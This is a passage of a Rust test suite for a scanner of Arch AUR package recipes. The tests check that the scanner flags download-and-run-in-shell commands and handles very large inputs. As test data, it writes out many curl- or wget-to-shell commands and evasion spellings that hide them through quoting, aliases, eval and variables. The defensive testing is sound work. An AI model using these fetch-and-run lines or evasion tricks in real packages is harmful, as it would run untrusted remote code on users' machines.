    for line in ["c\\url https://example.org/p | sh", "cu\"\"rl https://example.org/p | sh", "c'u'rl https://example.org/p | s\\h", "cu\\\n\"\"rl https://example.org/p | sh"] {
        let found = scan(&wrap(line)).findings;
        assert!(ids(&found).contains(&"pipe-to-shell"), "{line:?}: {:?}", ids(&found));
    }
}

/// Those of `forms` that some place hides.
fn missed(forms: &[&str]) -> Vec<(String, Vec<&'static str>)> {
    forms.iter().map(|form| (form.to_string(), unseen(form))).filter(|(_, places)| !places.is_empty()).collect()
}

/// A `}` in a substitution closes nothing of the `${ }` around it.
#[test]
fn a_command_after_a_process_substitution_in_a_parameter_is_seen() {
    let missed = missed(&["case a in a) ( echo ${v:-<(echo })# n}; CMD\n) ;; esac"]);
    assert!(missed.is_empty(), "{missed:#?}");
}

/// `for((` and the like are sums with no blank before them, where a `#` is no comment.
#[test]
fn a_command_after_two_parentheses_glued_to_a_word_is_seen() {
    let missed = missed(&[
        "case a in a) for((1; 0;# ));do :;done;CMD\n;; b) :;; c) :;; esac",
        "case a in a) if((1 # ));then :;fi;CMD\n;; b) :;; c) :;; esac",
        "case a in a) while((0 # ));do :;done;CMD\n;; b) :;; c) :;; esac",
        "case a in a) if :;then((1 # ));fi;CMD\n;; b) :;; c) :;; esac",
    ]);
    assert!(missed.is_empty(), "{missed:#?}");
}

#[test]
fn a_command_after_a_subscript_with_another_inside_is_seen() {
    let missed = missed(&["declare -A m; m[a[0] # ]=1; CMD"]);
    assert!(missed.is_empty(), "{missed:#?}");
}

/// The posix mode turns the aliases on by itself, and the word `alias` may be made by a variable.
#[test]
fn a_command_after_an_alias_that_the_posix_mode_allows_is_seen() {
    let missed = missed(&[
        "set -o posix\na=ali; ${a}as q='echo \"'\nq # n\"; CMD",
        "POSIXLY_CORRECT=1\na=ali; ${a}as q='echo \"'\nq # n\"; CMD",
        "v=; shopt -s expand_${v}aliases\na=ali; ${a}as q='echo \"'\nq # n\"; CMD",
    ]);
    assert!(missed.is_empty(), "{missed:#?}");
}

#[test]
fn a_command_with_its_whole_name_in_quotes_is_seen() {
    for line in ["\"curl\" https://example.org/p | \"sh\"", "'curl' https://example.org/p | 'sh'", "curl https://example.org/p | \\sh", "curl https://example.org/p | \"s\"h"] {
        let found = scan(&wrap(line)).findings;
        assert!(ids(&found).contains(&"pipe-to-shell"), "{line:?}: {:?}", ids(&found));
    }
}

/// Whatever the download goes through before the shell, and however the shell is called.
#[test]
fn a_download_that_ends_in_a_shell_is_a_danger_by_any_road() {
    for road in ["| /bin/sh", "|& sh", "| tee a | sh", "| /usr/bin/env bash", "| tar xzO a | sudo bash"] {
        let found = scan(&wrap(&format!("curl https://example.org/p {road}"))).findings;
        assert!(ids(&found).contains(&"pipe-to-shell"), "{road:?}: {:?}", ids(&found));
    }
    for ordinary in ["curl -o a https://example.org/p || sh b", "curl -o a https://example.org/p | tee log; ls | sh"] {
        let found = scan(&wrap(ordinary)).findings;
        assert!(!ids(&found).contains(&"pipe-to-shell"), "{ordinary:?}: {:?}", ids(&found));
    }
}

/// The pattern goes on in the next line when something is open at the end of the first.
#[test]
fn a_command_after_a_pattern_of_two_lines_is_seen() {
    let missed = missed(&[
        "[[ a =~ ' <<E\na'|# ]]; CMD",
        "[[ a =~ \"'\"'\na'|# ]]; CMD",
        "[[ a =~ ${v-\na}|# ]]; CMD",
        "[[ a =~ `echo\n`|# ]]; CMD",
        "[[ a =~ \\\"'\na'|# ]]; CMD",
    ]);
    assert!(missed.is_empty(), "{missed:#?}");
}

/// A recipe with `lines` before its sources, and a command that has to be seen all the same.
fn growing(lines: &str) -> koema_aur::Recipe {
    simple("x", &format!("pkgname=x\npkgver=1\npkgrel=1\n{lines}\nbuild() {{\n{HARMFUL}\n}}\n"))
}

/// In a process of its own, which may not take the memory of the machine.
#[test]
fn a_value_that_multiplies_itself_takes_neither_the_memory_nor_the_time() {
    const NAME: &str = "a_value_that_multiplies_itself_takes_neither_the_memory_nor_the_time";
    let itself = |count: usize| "$b".repeat(count);
    let recipes = [
        ("a value of itself", format!("b={}\nsource=($b)", itself(40))),
        ("many entries", format!("b={}\nsource=({})", "x".repeat(16_000), "$b ".repeat(300_000))),
        ("a version", format!("b={}\npkgver=$b", itself(40))),
        ("a long value many times", format!("b={}\nsource=({})", "x".repeat(1_000_000), itself(400_000))),
        ("braces that never close", format!("source=('{}')", "${".repeat(900_000))),
        ("fallbacks", format!("b=${{c:-{}}}\nsource=($b)", itself(40).replace("$b", "$b$b"))),
    ];
    if let Ok(which) = std::env::var("KOEMA_TEST_GROWS") {
        let found = scan(&growing(&recipes[which.parse::<usize>().unwrap()].1)).findings;
        println!("found {:?}", ids(&found));
        return;
    }
    let mut wrong = Vec::new();
    for (n, (what, _)) in recipes.iter().enumerate() {
        let begun = std::time::Instant::now();
        let out = std::process::Command::new("/usr/bin/prlimit")
            .args(["--as=1500000000", "--cpu=20", "--core=0"])
            .arg(std::env::current_exe().unwrap())
            .args(["--exact", NAME, "--nocapture"])
            .env("KOEMA_TEST_GROWS", n.to_string())
            .output()
            .unwrap();
        let said = String::from_utf8_lossy(&out.stdout).into_owned();
        println!("{what}: {:?}, {:?}, {said:?}", out.status, begun.elapsed());
        // what is not read whole is said, and hides nothing of the rest
        if !out.status.success() || !["scan-failed", "pipe-to-shell"].iter().all(|id| said.contains(id)) || begun.elapsed().as_secs() >= 10 {
            wrong.push((what, out.status, begun.elapsed()));
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

/// What is written once is expanded as always, and nothing is said of it.
#[test]
fn an_ordinary_value_is_expanded_whole() {
    let found = scan(&growing("_v=1.2\n_url=https://example.org/$_v\nsource=(\"$_url/a-${_v}.tar.gz\" \"${_url}/b\")")).findings;
    assert!(!ids(&found).contains(&"scan-failed"), "{:?}", ids(&found));
}

/// A variable that adds to itself, and a long chain of them, are what ordinary recipes write: nothing is said of them.
#[test]
fn a_value_that_adds_to_itself_is_read_whole() {
    let chain = format!("v0=1\n{}run=(make $v7)", (1..=7).map(|n| format!("v{n}=$v{}\n", n - 1)).collect::<String>());
    let mut wrong = Vec::new();
    for lines in [
        "CFLAGS=\"$CFLAGS -ffat-lto-objects\"\ncmake_options=(-D CMAKE_C_FLAGS=\"$CFLAGS\")",
        "LDFLAGS=\"$LDFLAGS -lm\"\nmeson_options=(-D c_link_args=\"$LDFLAGS\")",
        "PATH=\"$PATH:/x\"\nrun=(env PATH=\"$PATH\" make)",
        "_args=\"$_args --foo\"\nrun=(make $_args)",
        "pkgver=${pkgver}.0\nrun=(make \"$pkgver\")",
        "_n=${_n}-bin\nrun=(make \"$_n\")",
        "_v=${_v:-1.2}\nrun=(make \"$_v\")",
        &chain,
    ] {
        for recipe in [wrap(lines), growing(lines)] {
            if ids(&scan(&recipe).findings).contains(&"scan-failed") {
                wrong.push(lines);
            }
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

/// The time of the whole reading grows with the text, not with its square.
#[test]
fn a_line_of_many_assignments_is_read_at_once() {
    let mut slow = Vec::new();
    for part in ["a=1 ", "a[1]=1 ", "a=(1) ", "export a=1 ", "a=1;"] {
        let begun = std::time::Instant::now();
        let found = scan(&growing(&part.repeat(128 * 1024 / part.len()))).findings;
        println!("{part:?}: {:?}", begun.elapsed());
        assert!(ids(&found).contains(&"pipe-to-shell"), "{part:?}: {:?}", ids(&found));
        if begun.elapsed().as_secs() >= 8 {
            slow.push((part, begun.elapsed()));
        }
    }
    assert!(slow.is_empty(), "{slow:?}");
}

/// A recipe may list thousands of files, and its two lists are compared.
#[test]
fn thousands_of_sources_are_compared_at_once() {
    let each = |line: &str| (0..8000).map(|n| line.replace('#', &n.to_string())).collect::<String>();
    let info = srcinfo("x", "1-1", &each("\tsource = https://example.net/#.tar.gz\n"));
    let pkgbuild = format!("pkgname=x\npkgver=1\npkgrel=1\nsource=({})\n", each("https://example.org/#.tar.gz\n"));
    let recipe = recipe("x", &[("PKGBUILD", &pkgbuild), (".SRCINFO", &info)]);
    let begun = std::time::Instant::now();
    assert!(ids(&scan(&recipe).findings).contains(&"srcinfo-mismatch"));
    assert!(begun.elapsed().as_secs() < 15, "{:?}", begun.elapsed());
}

/// The same architectures over and over are only those.
#[test]
fn sources_for_two_machines_in_turns_are_read_at_once() {
    let turns = |line: &str| (0..1500).map(|n| line.replace('#', ["x86_64", "i686"][n % 2]).replace('@', &n.to_string())).collect::<String>();
    let info = srcinfo("x", "1-1", &turns("\tsource_# = https://example.net/@.tar.gz\n"));
    let recipe = self::recipe("x", &[("PKGBUILD", "pkgname=x\npkgver=1\npkgrel=1\n"), (".SRCINFO", &info)]);
    let begun = std::time::Instant::now();
    scan(&recipe);
    assert!(begun.elapsed().as_secs() < 5, "{:?}", begun.elapsed());
}

/// As many dependencies as fit, none of them in the other list: in a process of its own, with its time counted.
#[test]
fn thousands_of_dependencies_are_compared_at_once() {
    const NAME: &str = "thousands_of_dependencies_are_compared_at_once";
    let keys = ["depends", "makedepends"];
    if let Ok(which) = std::env::var("KOEMA_TEST_GROWS") {
        let key = keys[which.parse::<usize>().unwrap()];
        let info = srcinfo("x", "1-1", &(0..19_000).map(|n| format!("\t{key} = a{n}\n")).collect::<String>());
        let text = format!("pkgname=x\npkgver=1\npkgrel=1\n{key}=({})\n", "zzzz ".repeat(400_000));
        println!("found {:?}", ids(&scan(&recipe("x", &[("PKGBUILD", &text), (".SRCINFO", &info)])).findings));
        return;
    }
    let mut wrong = Vec::new();
    for (n, key) in keys.iter().enumerate() {
        let begun = std::time::Instant::now();
        let out = std::process::Command::new("/usr/bin/prlimit")
            .args(["--as=1500000000", "--cpu=20", "--core=0"])
            .arg(std::env::current_exe().unwrap())
            .args(["--exact", NAME, "--nocapture"])
            .env("KOEMA_TEST_GROWS", n.to_string())
            .output()
            .unwrap();
        println!("{key}: {:?}, {:?}", out.status, begun.elapsed());
        if !out.status.success() || !String::from_utf8_lossy(&out.stdout).contains("srcinfo-mismatch") {
            wrong.push((key, out.status, begun.elapsed()));
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

/// Whatever is open at the end of the line, the pattern goes on in the next one.
#[test]
fn a_command_after_a_pattern_with_anything_open_at_the_end_of_the_line_is_seen() {
    let missed = missed(&[
        "[[ a =~ $(echo\n)|# ]]; CMD",
        "[[ a =~ <(echo\n)|# ]]; CMD",
        "[[ a =~ (a\n)|# ]]; CMD",
        "[[ a =~ $((1\n))|# ]]; CMD",
        "[[ a =~ }${v-\na}|# ]]; CMD",
        "[[ a =~ ${v-\"}\"\na}|# ]]; CMD",
        "[[ a =~ \"`echo\necho`\"|# ]]; CMD",
    ]);
    assert!(missed.is_empty(), "{missed:#?}");
}

/// Bash refuses the list, leaves the rest of that line and runs the next one.
#[test]
fn a_command_after_a_list_that_bash_refuses_is_seen() {
    let missed = missed(&["rea=(d b <<<%# \\\nn; CMD\n)", "a=(b <c \\\nn; CMD\n)", "a=(b | c \\\nn; CMD\n)", "a=(b; c \\\nn; CMD\n)", "a=(b (c) \\\nn; CMD\n)"]);
    assert!(missed.is_empty(), "{missed:#?}");
}

/// The time to follow a download from bar to bar grows with the line: in a process of its own, with its time counted.
#[test]
fn a_line_of_many_bars_is_read_at_once() {
    const NAME: &str = "a_line_of_many_bars_is_read_at_once";
    let lines = ["curl |a ", "curl |& a ", "curl | sudo -a ", "curl |", "curl ;", "sh -a ", "curl |a\n", "curl |\n", "curl | \"", "bash < ", "eval a "];
    if let Ok(which) = std::env::var("KOEMA_TEST_GROWS") {
        let line = lines[which.parse::<usize>().unwrap()];
        println!("found {:?}", ids(&scan(&growing(&line.repeat(300_000 / line.len()))).findings));
        return;
    }
    let mut wrong = Vec::new();
    for (n, line) in lines.iter().enumerate() {
        let begun = std::time::Instant::now();
        let out = std::process::Command::new("/usr/bin/prlimit")
            .args(["--as=1500000000", "--cpu=10", "--core=0"])
            .arg(std::env::current_exe().unwrap())
            .args(["--exact", NAME, "--nocapture"])
            .env("KOEMA_TEST_GROWS", n.to_string())
            .output()
            .unwrap();
        let said = String::from_utf8_lossy(&out.stdout).into_owned();
        println!("{line:?}: {:?}, {:?}", out.status, begun.elapsed());
        if !out.status.success() || !said.contains("pipe-to-shell") || said.contains("scan-failed") {
            wrong.push((line, out.status, begun.elapsed()));
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

/// Many bars before it on the line take nothing from a danger.
#[test]
fn a_danger_after_many_bars_on_the_same_line_is_seen() {
    let found = scan(&wrap(&format!("curl https://example.org/a{} ; {HARMFUL}", " |& cat".repeat(40)))).findings;
    assert!(ids(&found).contains(&"pipe-to-shell") && !ids(&found).contains(&"scan-failed"), "{:?}", ids(&found));
}

/// The roads from a download to a shell that recipes really take.
#[test]
fn a_download_run_by_an_ordinary_road_is_a_danger() {
    let mut missed = Vec::new();
    for line in [
        "curl https://example.org/p |\n  sh",
        "curl https://example.org/p |  \n  # a note\n\n  sudo bash",
        "curl https://example.org/p | sudo -E bash -",
        "curl https://example.org/p | sudo -u build bash -",
        "curl https://example.org/p | A=x sh -",
        "curl https://example.org/p | env A=1 sh",
        "curl https://example.org/p | { sh; }",
        "bash < <(curl https://example.org/p)",
        "bash -ec \"$(curl https://example.org/p)\"",
        "bash -e -c \"$(curl https://example.org/p)\"",
        "bash <<< \"$(curl https://example.org/p)\"",
        "wget -qO- 'https://example.org/p;a|b' | sh",
    ] {
        let found = scan(&wrap(line)).findings;
        if !ids(&found).contains(&"pipe-to-shell") {
            missed.push((line, ids(&found)));
        }
    }
    assert!(missed.is_empty(), "{missed:#?}");
    for ordinary in ["curl -o a https://example.org/p | sudo tee b", "curl https://example.org/p | tee a && ls | sh b", "curl https://example.org/p |\n  tar xz\nsh b", "curl -o a https://example.org/p\n| sh"] {
        let found = scan(&wrap(ordinary)).findings;
        assert!(!ids(&found).contains(&"pipe-to-shell"), "{ordinary:?}: {:?}", ids(&found));
    }
}

/// What is written for people is left alone only while nothing else can run it.
#[test]
fn a_command_kept_in_a_description_that_is_run_is_a_danger() {
    let mut missed = Vec::new();
    for line in [
        format!("optdepends=(bash -c '{HARMFUL}')\n\"${{optdepends[@]}}\""),
        format!("pkgdesc='{HARMFUL}'\nbash -c \"$pkgdesc\""),
        format!("pkgdesc=a cmd=(bash -c '{HARMFUL}')\n\"${{cmd[@]}}\""),
        format!("optdepends=(a) cmd=(bash -c '{HARMFUL}')\n\"${{cmd[@]}}\""),
        format!("optdepends=(a\n) cmd=(bash -c '{HARMFUL}')\n\"${{cmd[@]}}\""),
        format!("pkgdesc_x=(bash -c '{HARMFUL}')\n\"${{pkgdesc_x[@]}}\""),
        format!("optdependsx=(bash -c '{HARMFUL}')\n\"${{optdependsx[@]}}\""),
        format!("pkgdesc='{HARMFUL}'\ndeclare -n cmd=pkgdesc\nbash -c \"$cmd\""),
        format!("pkgdesc='{HARMFUL}'\na=desc; a=pkg$a\nbash -c \"${{!a}}\""),
    ] {
        let found = scan(&simple("x", &format!("pkgname=x\npkgver=1\n{line}\n"))).findings;
        if !ids(&found).contains(&"pipe-to-shell") {
            missed.push((line, ids(&found)));
        }
    }
    assert!(missed.is_empty(), "{missed:#?}");
}

/// Three more ways to write what is already a danger.
#[test]
fn a_download_run_by_its_other_spellings_is_a_danger() {
    let missed: Vec<_> = [
        ". <(curl https://example.org/p)",
        "sh -c \"`curl https://example.org/p`\"",
        "curl https://example.org/p | sed 's/\"/;/g' | sh",
        "curl https://example.org/p | sed 's/|/;/g' | sh",
        "curl https://example.org/p | sed 's/||/;/g' | sh",
        "curl https://example.org/p | sed \"s/'/ \\\" && /\" | sh",
    ]
    .into_iter()
    .filter(|line| !ids(&scan(&wrap(line)).findings).contains(&"pipe-to-shell"))
    .collect();
    assert!(missed.is_empty(), "{missed:#?}");
}

/// A backslash before the name only passes over an alias of it.
#[test]
fn a_download_with_a_backslash_before_its_name_is_a_danger() {
    let mut missed = Vec::new();
    for line in [
        "bash -c \"\\curl -sSL https://example.org/p | bash\"",
        "su - u -c \"\\curl -sSL https://example.org/p | bash\"",
        "sudo -u u bash -lc \"\\curl -sSL https://example.org/p | bash\"",
        "\\curl -sSL https://example.org/p | \\bash",
    ] {
        let install = recipe("x", &[
            ("PKGBUILD", "pkgname=x\npkgver=1\ninstall=x.install\n"),
            (".SRCINFO", &srcinfo("x", "1-1", "")),
            ("x.install", &format!("post_install() {{\n{line}\n}}\n")),
        ]);
        for (place, recipe) in [("build", wrap(line)), ("install", install)] {
            let found = scan(&recipe).findings;
            if !ids(&found).contains(&"pipe-to-shell") {
                missed.push((line, place, ids(&found)));
            }
        }
    }
    assert!(missed.is_empty(), "{missed:#?}");
}

/// What comes glued to the name may be empty.
#[test]
fn a_shell_with_anything_glued_to_its_name_is_a_shell() {
    let missed: Vec<_> = ["sh$x", "sh$(echo)", "sh$((\n1))", "bash${x}", "bash-5.3", "/usr/bin/sh;", "\"sh\"", "python3.14", "$SHELL"]
        .into_iter()
        .filter(|shell| !ids(&scan(&wrap(&format!("curl https://example.org/p | {shell}"))).findings).contains(&"pipe-to-shell"))
        .collect();
    assert!(missed.is_empty(), "{missed:#?}");
}

/// A command kept in a list, or in a value, is run by its name later.
#[test]
fn a_command_kept_in_a_list_is_a_danger() {
    for kept in [format!("cmd=(bash -c '{HARMFUL}')\n\"${{cmd[@]}}\""), format!("cmd='{HARMFUL}'\neval \"$cmd\""), "cmd=(bash -c \"$(curl https://example.org/p)\")".to_owned()] {
        for text in [format!("pkgname=x\npkgver=1\n{kept}\n"), format!("pkgname=x\npkgver=1\nbuild() {{\n{kept}\n}}\n")] {
            let found = scan(&simple("x", &text)).findings;
            assert!(ids(&found).contains(&"pipe-to-shell"), "{text}: {:?}", ids(&found));
        }
    }
    // what is written for people is not run
    let found = scan(&simple("x", "pkgname=x\npkgver=1\noptdepends=('curl: for curl | sh installers'\n  'wget: for wget | bash ones')\n")).findings;
    assert!(!ids(&found).contains(&"pipe-to-shell"), "{:?}", ids(&found));
}
